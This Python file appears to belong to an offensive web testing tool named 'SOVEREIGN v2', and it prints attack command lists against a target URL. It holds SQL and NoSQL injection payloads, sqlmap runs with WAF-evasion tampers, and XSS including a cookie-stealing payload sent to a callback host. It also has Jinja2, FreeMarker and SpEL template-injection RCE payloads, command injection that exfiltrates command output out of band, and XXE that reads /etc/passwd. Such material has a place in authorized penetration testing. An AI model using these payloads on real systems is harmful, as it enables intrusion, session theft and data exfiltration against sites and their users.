"""SOVEREIGN v2 — Deep Injection Testing
Tests all injection classes using context-aware approach:
identify the interpreter first, then derive the test from grammar difference (ASD theory)
"""
import os

def S(t): print(f"\n\033[96m{'═'*58}\n  {t}\n{'═'*58}\033[0m")
def s(t): print(f"\n\033[94m  ▸ {t}\033[0m")
def C(c,d=""): 
    if d: print(f"\033[90m    # {d}\033[0m")
    print(f"\033[93m    $ {c}\033[0m")
def I(t): print(f"\033[90m    {t}\033[0m")

def run(target, url, out):
    S("DEEP INJECTION — ASD Theory: Find Interpreter Gaps")
    I("For each injection: identify I1 (app) and I2 (interpreter), test the grammar gap")

    s("SQL Injection — Multi-database, Multi-context")
    I("ASD: App sees user string. DB engine sees SQL syntax. Test the gap.")
    sqli_cmds = [
        ("Time-based detection across all DB engines",
         [f"# MySQL/MariaDB",
          f"curl -s -o /dev/null -w '%{{time_total}}\\n' '{url}?id=1 AND SLEEP(5)--+-'",
          f"# MSSQL",
          f"curl -s -o /dev/null -w '%{{time_total}}\\n' \"{url}?id=1;WAITFOR DELAY '0:0:5'--\"",
          f"# PostgreSQL",
          f"curl -s -o /dev/null -w '%{{time_total}}\\n' '{url}?id=1;SELECT pg_sleep(5)--'",
          f"# Oracle",
          f"curl -s -o /dev/null -w '%{{time_total}}\\n' '{url}?id=1 AND 1=DBMS_PIPE.RECEIVE_MESSAGE(CHR(99)||CHR(104)||CHR(114),5)--'"]),
        ("WAF-aware sqlmap with tampers",
         [f"sqlmap -u '{url}?id=1' --dbs --batch --random-agent --tamper=space2comment,between,charencode,randomcase",
          f"sqlmap -u '{url}?id=1' --dbs --batch --tamper=apostrophemask,apostrophenullencode,base64encode",
          f"sqlmap -u '{url}' --data='q=test&id=1' --dbs --batch --level=5 --risk=3",
          f"sqlmap -u '{url}' --headers='X-Forwarded-For: 1*' --dbs --batch",
          f"sqlmap -u '{url}' --cookie='session=YOURS*' --dbs --batch"]),
        ("Out-of-band SQLi (blind confirmation via DNS)",
         [f"# MySQL OOB",
          f"# Payload: ' AND (SELECT LOAD_FILE(CONCAT('\\\\\\\\\\\\\\\\',version(),'.YOUR.interactsh.com\\\\\\\\a')))--+-",
          f"# MSSQL OOB",
          f"# Payload: '; exec master..xp_dirtree '\\\\\\\\YOUR.interactsh.com\\\\a'--",
          f"# Oracle OOB",
          f"# Payload: ' UNION SELECT UTL_HTTP.REQUEST('http://YOUR.interactsh.com') FROM dual--",
          f"interactsh-client -v  # Monitor for DNS callbacks"]),
        ("Second-order SQLi (stored then triggered)",
         [f"# Register with payload username, then trigger in profile/update query",
          f"curl -s -X POST {url}/register -d 'username=admin%27--&email=test@test.com&pass=P@ss1'",
          f"# Login and go to profile — UPDATE query may be vulnerable",
          f"curl -s '{url}/profile' -H 'Cookie: SESSION_AFTER_REGISTRATION'"]),
        ("NoSQL Injection — MongoDB",
         [f"curl -s -X POST {url}/login -H 'Content-Type: application/json' -d '{{\"user\":{{\"$gt\":\"\"}},\"pass\":{{\"$gt\":\"\"}}}}'",
          f"curl -s '{url}/api/users?filter[username][$ne]=x'",
          f"curl -s '{url}/api/users?username[$regex]=^admin'",
          f"curl -s -X POST {url}/login -H 'Content-Type: application/json' -d '{{\"user\":\"admin\",\"pass\":{{\"$regex\":\".*\"}}}}'",
          f"curl -s '{url}/api/items?search={{\"$where\":\"sleep(5000)\"}}'"]),
    ]
    for name, cmds in sqli_cmds:
        C(f"# === {name} ===")
        for cmd in cmds:
            C(cmd) if cmd.startswith(("curl","sqlmap","inter")) else I(cmd.lstrip("# "))

    s("XSS — Context-Aware Testing")
    I("ASD: App sees text. Browser HTML+JS engine sees executable. Test context by context.")
    xss_cmds = [
        ("HTML context detection",
         [f"# Submit and check where/how reflected",
          f"curl -s '{url}?q=SOVEREIGN_MARKER_1337' | grep -n 'SOVEREIGN_MARKER'",
          f"# Then use context-appropriate payload"]),
        ("All-context polyglot",
         [f"# One payload covering multiple contexts",
          f"POLY='jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert(origin)//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert(origin)//'",
          f"curl -s '{url}?q=$POLY' | grep -i 'alert\\|onerror\\|onload'"]),
        ("Dalfox — advanced XSS scanner",
         [f"dalfox url '{url}?q=test' --silence --output {out}/dalfox.txt",
          f"cat {out}/param_candidates.txt | dalfox pipe --silence >> {out}/dalfox.txt",
          f"dalfox url '{url}' --data 'q=test&name=test' --silence"]),
        ("Stored XSS hunting — high value locations",
         [f"# Test every persistent field: profile, comments, tickets, reviews",
          f"curl -s -X POST {url}/api/v1/profile -H 'Authorization: Bearer TOKEN' -H 'Content-Type: application/json' -d '{{\"bio\":\"<img src=x onerror=fetch(\\\"http://YOUR.interactsh.com/\\\"+document.cookie)>\" }}'",
          f"# Blind XSS payload for admin panels",
          f"# <script src=//YOUR.interactsh.com/blind></script>",
          f"interactsh-client -v  # Wait for callback when admin views"]),
        ("DOM XSS via fragment and referrer",
         [f"# Test location.hash",
          f"curl -s '{url}#<img src=x onerror=alert(1)>' | grep -i 'onerror'",
          f"# Test referrer reflection in JS",
          f"curl -s '{url}/page' -H 'Referer: javascript:alert(1)' | grep -i 'referrer'"]),
        ("SSTI — All template engines",
         [f"# Detection polyglot",
          f"curl -s '{url}?name=${{{{7*7}}}}' | grep '49'",
          f"curl -s '{url}?name=${{7*7}}' | grep '49'",
          f"curl -s '{url}?name=#{{7*7}}' | grep '49'",
          f"curl -s '{url}?name=@(7*7)' | grep '49'",
          f"# Jinja2 RCE",
          f"curl -s '{url}?name={{{{config.__class__.__init__.__globals__[\"os\"].popen(\"id\").read()}}}}'",
          f"# FreeMarker RCE",
          f"curl -s -X POST {url}/render -d 'template=<#assign+ex=\"freemarker.template.utility.Execute\"?new()>${{ex(\"id\")}}'",
          f"# SpEL (Spring) RCE",
          f"curl -s '{url}?expr=#{{T(java.lang.Runtime).getRuntime().exec(new+String[])}}'"]),
    ]
    for name, cmds in xss_cmds:
        C(f"# === {name} ===")
        for cmd in cmds:
            C(cmd) if not cmd.startswith("#") else I(cmd.lstrip("# "))

    s("Command Injection — Beyond Semicolons")
    I("ASD: App sees argument. OS shell sees command chain. Test all separators.")
    cmd_inj = [
        f"# Test all metacharacters systematically",
        f"for payload in ';id' '|id' '||id' '&&id' '`id`' '$(id)' '%0aid' '%0a id' '\\nid'; do",
        f"  echo \"Testing: $payload\"",
        f"  curl -s \"{url}/diagnostic?host=127.0.0.1$payload\" | grep -iE 'uid=|root|daemon'",
        f"done",
        f"# Blind command injection via time",
        f"time curl -s \"{url}/ping?ip=127.0.0.1;sleep+5\"",
        f"# OOB confirmation",
        f"curl -s \"{url}/ping?ip=127.0.0.1;curl+http://YOUR.interactsh.com/$(id|base64)\"",
        f"# Filename injection in uploads",
        f"# Upload file named: test;id;.jpg or test$(id).jpg",
        f"curl -s -F 'file=@/dev/null;filename=test;id;.jpg' {url}/upload",
    ]
    for cmd in cmd_inj:
        C(cmd) if not cmd.startswith("#") else I(cmd.lstrip("# "))

    s("XXE — All Entry Points")
    xxe_payloads = [
        (f"# Classic XXE — read /etc/passwd","cat > /tmp/xxe.xml << 'EOF'\n<?xml version='1.0'?><!DOCTYPE r [<!ENTITY x SYSTEM 'file:///etc/passwd'>]><r>&x;</r>\nEOF\ncurl -s -X POST {url}/parse -H 'Content-Type: application/xml' -d @/tmp/xxe.xml"),
        (f"# Blind OOB XXE via DTD","# Host this DTD on your server:\n# <!ENTITY % file SYSTEM 'file:///etc/passwd'>\n# <!ENTITY % eval '<!ENTITY &#x25; ex SYSTEM \"http://YOUR.interactsh.com/?f=%file;\">'>\n# %eval; %ex;\ncurl -s -X POST {url}/parse -H 'Content-Type: application/xml' -d '<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY % dtd SYSTEM \"http://YOUR.interactsh.com/evil.dtd\"> %dtd;]><r/>'"),
        (f"# SVG XXE","echo '<svg xmlns=\"http://www.w3.org/2000/svg\"><image href=\"file:///etc/passwd\" /></svg>' > /tmp/xxe.svg\ncurl -s -F 'file=@/tmp/xxe.svg' {url}/upload"),
        (f"# XLSX XXE — office file","# Create XLSX, replace xl/workbook.xml with XXE payload\n# python3 xxe_xlsx.py {url}/import"),
    ]
    for note, cmd in xxe_payloads:
        C(note)
        C(cmd)

    print(f"\n\033[92m[✓] Injection analysis complete\033[0m")
